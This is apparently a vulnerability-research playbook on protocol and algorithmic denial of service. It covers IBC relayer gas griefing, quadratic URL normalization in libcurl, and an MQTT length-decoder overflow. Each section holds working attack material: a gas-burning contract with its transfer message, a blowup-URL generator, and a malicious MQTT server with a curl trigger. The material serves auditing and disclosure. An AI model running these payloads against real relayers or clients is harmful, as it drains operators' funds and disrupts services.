# Protocol-Level and Algorithmic Denial of Service Techniques

## Overview

Protocol-level and algorithmic DoS vulnerabilities exploit flaws in input parsing, variable-length field decoding, or attacker-controlled data processed with superlinear time complexity. Unlike volumetric attacks, single crafted packet or URL can destabilize parsers, drain economic resources, or cause stream desynchronization. They arise in blockchain relay middleware, HTTP client libraries, and IoT protocol stacks.

## Indicators of Vulnerability

- IBC callbacks with hardcoded gas limits where relayer pays execution costs on behalf of sender
- Permissionless relay or meta-transaction infrastructure where third party funds execution without capping attacker-controlled costs
- URL path normalization using backward scans of output buffer for `../` sequences (O(n²) pattern)
- Variable-length integer decoders lacking iteration cap matching protocol's maximum byte count
- Encoder/decoder asymmetry: encoder enforces size limit, decoder does not
- Protocol parsers where malformed length field advances read pointer without contributing to decoded value
- 32-bit builds with `size_t` multiplier accumulation loops

---

## Technique 1: IBC Relayer Economic Griefing via Memo Callback Gas

**Severity:** High

### Exploitation Methodology

IBC Callbacks middleware executes source callback (specified in packet's `memo` field) when relayer processes `MsgAcknowledgement`. Hardcoded `DefaultGasLimitForCallback` (1,000,000 gas) defines max callback gas.

Attack exploits relayer pay/earn asymmetry:

1. Deploy "gas burner" contract consuming near callback limit (990,000 gas) but returning success — no out-of-gas error.
2. Relayer simulation passes (callback succeeded) → broadcasts and pays ~1,000,000 gas.
3. Relayer profit: ~0 gas (no ICS-29) or ~300,000 gas (with ICS-29) — far below cost.
4. Repeat drains relayer's on-chain balance → channel abandonment.

Inspect:
- `app/app.go` — locate `DefaultGasLimitForCallback` (confirm hardcoded)
- IBC Callbacks middleware — verify no per-callback cost charged to packet sender
- ICS-29 fee config — determine relayer fee income

### Example

**Confirm hardcoded gas limit:**

```go
ibcCallbacksMiddleware := ibccallbacks.NewIBCMiddleware(
    ibcTransferStack,
    channelKeeper,
    authzKeeper,
    wasmKeeper,
    icaControllerKeeper,
    DefaultGasLimitForCallback,  // hardcoded; attacker targets this ceiling
)
```

**Gas burner EVM contract:**

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract GasBurner {
    function IBCReceivePacketCallback(
        ICS27Packet calldata packet,
        bytes calldata ack
    ) external returns (bool) {
        uint256 gasTarget = 990000; // just under DefaultGasLimitForCallback
        uint256 dummy = 0;
        while (gasleft() > gasTarget) {
            dummy = uint256(keccak256(abi.encode(dummy, block.timestamp)));
        }
        return true;  // success → relayer simulation passes
    }
}
```

**Send `MsgTransfer` with gas burner as source callback:**

```json
{
  "source_port": "transfer",
  "source_channel": "channel-0",
  "token": { "denom": "uatom", "amount": "1" },
  "sender": "cosmos1attacker...",
  "receiver": "cosmos1receiver...",
  "memo": "{\"src_callback\": {\"address\": \"0xGasBurnerContractAddress\"}}"
}
```

---

## Technique 2: URL Path Normalization Quadratic Complexity

**Severity:** High

### Exploitation Methodology

URL path normalization functions resolving `../` per RFC 3986 §5.2.4 exhibit O(n²) complexity when using backward-scan (`memrchr()`) over full output buffer per `/../` encountered:

```
n + (n-1) + (n-2) + ... + 1 = O(n²)
```

In libcurl `lib/urlapi.c`, `dedotdotify()` (lines 794–898) implements this. Input limit: `CURL_MAX_INPUT_LENGTH` = 8 MB.

**Critical:** Processing occurs before any network I/O. Server-side HTTP 414 does not protect local parser. Relevant anywhere untrusted URLs are parsed: SSRF validators, redirect handlers, AI/MCP tool fetch services.

### Example

**Generate malicious URL:**

```python
n = 10000
segments = '/a' * n
dotdots = '/../' * n
url = f'http://target.example.com{segments}{dotdots}'
print(url)
```

**Timing benchmark confirming quadratic scaling:**

```python
import time, subprocess

sizes = [100, 1000, 10000, 50000]
baseline_time = None

for n in sizes:
    segments = '/a' * n
    dotdots = '/../' * n
    url = f'http://target.example.com{segments}{dotdots}'

    start = time.perf_counter()
    subprocess.run(['curl', '--url-query', '', url], capture_output=True)
    elapsed = time.perf_counter() - start

    if baseline_time is None:
        baseline_time = elapsed

    ratio = elapsed / baseline_time if baseline_time > 0 else 1.0
    path_len = len(segments) + len(dotdots)
    print(f"n={n:6d}  path_len={path_len:8d}  time={elapsed:.6f}s  ratio={ratio:.1f}x")
```

**Expected output for quadratic implementation:**

| Segments | Path Length | Processing Time | Ratio |
|----------|-------------|-----------------|-------|
| 100 | 690 bytes | 0.000012s | 1.0x |
| 1,000 | 7,890 bytes | 0.000028s | 2.3x |
| 10,000 | 88,890 bytes | 0.000271s | 22.6x |
| 50,000 | 488,890 bytes | 0.001383s | 115.3x |

Linear implementation: 10x input → 10x time. Ratios growing faster than n confirm superlinear.

---

## Technique 3: MQTT Remaining-Length Decoder Integer Overflow

**Severity:** High

### Exploitation Methodology

MQTT v3.1.1 Remaining Length field: variable-length encoding capped at four bytes (max 268,435,455). When decoder iterates continuation bytes without enforcing four-byte cap, two failure modes arise:

**Protocol desynchronization (all architectures):** Consuming >4 bytes for Remaining Length shifts read pointer. Payload bytes misinterpreted as length field → stream desynchronized.

**Silent length truncation (32-bit):** In decoders accumulating length via `size_t` multiplier, `mult *= 128` overflows to zero after five iterations on 32-bit. Continuation bytes advance input pointer but add nothing to decoded length.

Root cause: encoder enforces four-byte limit; decoder does not.

**libcurl `lib/mqtt.c`:**

```c
// ENCODER: correctly limits to 4 bytes
for(i = 0; (len > 0) && (i < 4); i++) { /* ... */ }

// DECODER: no iteration limit
for(i = 0; (i < buflen) && (encoded & 128); i++) {
    encoded = buf[i];
    len += (encoded & 127) * mult;
    mult *= 128;  // 32-bit: overflows to 0 at iteration 4
}
```

**Integer overflow on 32-bit `size_t`:**

| Iteration | `mult` value | After `*= 128` | Notes |
|-----------|--------------|-----------------|-------|
| 0 | 1 | 128 | Normal |
| 1 | 128 | 16,384 | Normal |
| 2 | 16,384 | 2,097,152 | Normal |
| 3 | 2,097,152 | 268,435,456 | Last valid |
| 4 | 268,435,456 | **0** (overflow) | All further bytes contribute 0 |

No memory corruption — impact limited to availability.

### Example

**Malicious MQTT server:**

```python
import socket

def build_malformed_connack():
    packet = b'\x20'                        # CONNACK packet type
    packet += b'\x80\x80\x80\x80\x80\x01'  # 6-byte Remaining Length (spec max: 4)
    packet += b'\x00\x00'                   # session present + return code
    return packet

def serve_malformed_mqtt(host='0.0.0.0', port=1883):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((host, port))
        s.listen(1)
        conn, addr = s.accept()
        with conn:
            data = conn.recv(1024)
            conn.sendall(build_malformed_connack())

serve_malformed_mqtt()
```

**Trigger against target MQTT client:**

```bash
curl --mqtt-broker mqtt://target.example.com:1883 \
     --upload-file /dev/null \
     --url 'mqtt://target.example.com/topic'
# Expected: CURLE_WEIRD_SERVER_REPLY, unexpected disconnect, or protocol error loop
```

---

## Validation and Impact Demonstration

### Technique 1: IBC Relayer Economic Griefing

**CONFIRM:** Review `app/app.go` for hardcoded `DefaultGasLimitForCallback`. Confirm not supplied by packet sender; relayer pays from own balance.

**EXPLOIT:** Deploy gas burner. Send `MsgTransfer` with contract in `memo.src_callback`. Compare relayer gas expenditure vs. fee received.

**POC:** Repeat 10–20 times, record declining relayer balance. Demonstrate channel abandonment when balance drops below relay minimum. Severity: **High** — attacker with minimal tokens drains infrastructure-critical relayers.

---

### Technique 2: URL Path Normalization Quadratic Complexity

**CONFIRM:** Identify normalization function. Check for backward scan (`memrchr`, `lastIndexOf`, `rfind`) inside `../` loop without fixed-segment-count optimization.
**EXPLOIT:** Run timing benchmark at n = 100, 1,000, 10,000, 50,000. Ratios growing faster than linearly confirm superlinear complexity.
**POC:** Generate URL at input limit (8 MB for libcurl), record parse time. Severity: **High** in server-side contexts (SSRF validators, redirect handlers, MCP fetch tools).

---

### Technique 3: MQTT Remaining-Length Decoder Integer Overflow

**CONFIRM:** Audit decoder for `mult *= 128` loop. Verify absence of `i < 4` guard. Confirm `mult` type is `size_t`; confirm 32-bit build (or desynchronization impact on all archs).
**EXPLOIT:** Serve malformed CONNACK. Observe `CURLE_WEIRD_SERVER_REPLY` or unexpected disconnect.
**POC:** Demonstrate protocol error loop with no recovery without reconnect. Severity: **High** for 32-bit deployments; desynchronization applies to all architectures.

---

## Key Takeaways

- **Economic griefing** doesn't require crashing — attacking profit model of relay infrastructure causes service abandonment via financial attrition. Any system where third party pays for untrusted sender's execution is a candidate.
- **Encoder/decoder asymmetry** is high-signal indicator: if encoder enforces spec limit that decoder doesn't, decoder is unconditionally vulnerable to crafted input.
- **Algorithmic complexity DoS**: demonstrate with timing at multiple input sizes and show scaling curve. Absolute time may be small; amplification ratio reveals class.
- **Variable-length integer decoding** is attack surface in any protocol using it: MQTT Remaining Length, Protocol Buffers varints, ASN.1 BER length octets, HTTP/2 HPACK integers. Always verify iteration limits match specification's max byte count.
- **Pre-network-I/O processing** (local URL parsing, local packet decoding) bypasses server-side size limits entirely. Test these paths separately from network-facing controls.
